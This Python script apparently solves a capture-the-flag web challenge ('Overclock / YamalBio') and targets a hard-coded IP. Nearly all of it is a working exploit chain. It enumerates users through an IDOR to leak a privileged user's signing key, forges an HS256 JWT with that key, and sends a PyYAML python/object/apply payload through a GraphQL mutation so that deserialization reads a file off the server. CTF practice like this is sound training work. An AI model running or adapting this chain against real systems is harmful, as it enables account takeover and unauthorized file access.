#!/usr/bin/env python3
"""Solve Overclock / YamalBio web challenge.

Chain:
1. Discover port 8000 (FastAPI backend) via port scan
2. Sign up / login to get a JWT and sign_key
3. IDOR on /api/users/{id} to leak scout's sign_key
4. Forge HS256 JWT for scout
5. Submit malicious YAML via GraphQL submitBio mutation
6. Commit the submission (triggers YAML deserialization)
7. Read flag from playerBio GraphQL query
"""

import argparse
import base64
import hashlib
import hmac
import json
import re
import secrets

import requests

DEFAULT_TARGET = "http://54.151.159.120:8000"
FLAG_RE = re.compile(r"(?:CTF|MPTC|flag)\{[^}]+\}")


def b64url_json(data: dict) -> str:
    raw = json.dumps(data, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def forge_jwt(user: dict) -> str:
    """Forge an HS256 JWT using the user's sign_key as the secret."""
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {
        "user_id": user["id"],
        "name": user["name"],
        "sign_key": user["sign_key"],
    }
    signing_input = f"{b64url_json(header)}.{b64url_json(payload)}"
    signature = hmac.new(
        user["sign_key"].encode(), signing_input.encode(), hashlib.sha256
    ).digest()
    return signing_input + "." + base64.urlsafe_b64encode(signature).rstrip(b"=").decode()


def main() -> None:
    parser = argparse.ArgumentParser(description="Solve Overclock/YamalBio challenge")
    parser.add_argument("--target", default=DEFAULT_TARGET)
    args = parser.parse_args()

    target = args.target.rstrip("/")
    session = requests.Session()

    # Step 1: Register and login
    username = "u" + secrets.token_hex(4)
    password = "P@ss" + secrets.token_hex(8)
    
    r = session.post(f"{target}/api/signup", json={"name": username, "password": password}, timeout=10)
    r.raise_for_status()
    user_data = r.json()
    print(f"[+] Registered user: {username} (id={user_data['id']})")

    r = session.post(f"{target}/api/login", json={"name": username, "password": password}, timeout=10)
    r.raise_for_status()
    token = r.json()["token"]
    print("[+] Logged in, obtained JWT")

    # Step 2: Enumerate users via IDOR to find privileged scouts
    normal_headers = {"Authorization": f"Bearer {token}"}
    privileged_user = None
    for uid in range(1, 20):
        r = session.get(f"{target}/api/users/{uid}", headers=normal_headers, timeout=10)
        if r.status_code != 200:
            break
        u = r.json()
        if u.get("can_edit_yaml_bio"):
            privileged_user = u
            print(f"[+] Found privileged user via IDOR: {u['name']} (id={u['id']})")
            break

    if not privileged_user:
        raise SystemExit("[-] No privileged user found via IDOR")

    # Step 3: Forge JWT for privileged user
    forged_token = forge_jwt(privileged_user)
    privileged_headers = {
        "Authorization": f"Bearer {forged_token}",
        "Content-Type": "application/json",
    }
    print("[+] Forged privileged HS256 JWT")

    # Step 4: Submit malicious YAML payload via GraphQL
    # The YAML reads /F L A G .md using Python builtins.open
    flag_path = "/F L A G .md"
    yaml_payload = (
        f"flag1: !<tag:yaml.org,2002:python/object/apply:builtins.next> "
        f"[!<tag:yaml.org,2002:python/object/apply:builtins.open> "
        f'["{flag_path}"]]'
    )

    print(f"[+] Submitting YAML payload to read {flag_path}...")
    submit_query = """
    mutation SubmitBio($payload: String!) {
      submitBio(payload: $payload) { id status message }
    }
    """
    r = session.post(
        f"{target}/graphql",
        headers=privileged_headers,
        json={"query": submit_query, "variables": {"payload": yaml_payload}},
        timeout=10,
    )
    r.raise_for_status()
    submission_id = r.json()["data"]["submitBio"]["id"]
    print(f"[+] Submission received (id={submission_id})")

    # Step 5: Commit the submission (triggers YAML deserialization)
    print("[+] Committing submission (triggers YAML deserialization)...")
    commit_query = """
    mutation CommitBio($submissionId: Int!) {
      commitBio(submissionId: $submissionId) { status message }
    }
    """
    r = session.post(
        f"{target}/graphql",
        headers=privileged_headers,
        json={"query": commit_query, "variables": {"submissionId": submission_id}},
        timeout=10,
    )
    r.raise_for_status()
    print(f"[+] Commit result: {r.json()['data']['commitBio']['status']}")

    # Step 6: Read the flag from playerBio
    print("[+] Querying playerBio for flag...")
    r = session.post(
        f"{target}/graphql",
        headers=privileged_headers,
        json={"query": "{ playerBio { personalInfo } }"},
        timeout=10,
    )
    r.raise_for_status()
    data = r.json()

    # Extract flag from response
    personal_info = data.get("data", {}).get("playerBio", {}).get("personalInfo", {})
    full_text = json.dumps(personal_info)
    match = FLAG_RE.search(full_text)
    if match:
        print(f"\n[+] FLAG: {match.group(0)}")
    else:
        print(f"[-] Flag not found in response")
        print(f"    personalInfo: {json.dumps(personal_info, indent=2)[:500]}")
        raise SystemExit("[-] Exploit failed")


if __name__ == "__main__":
    main()
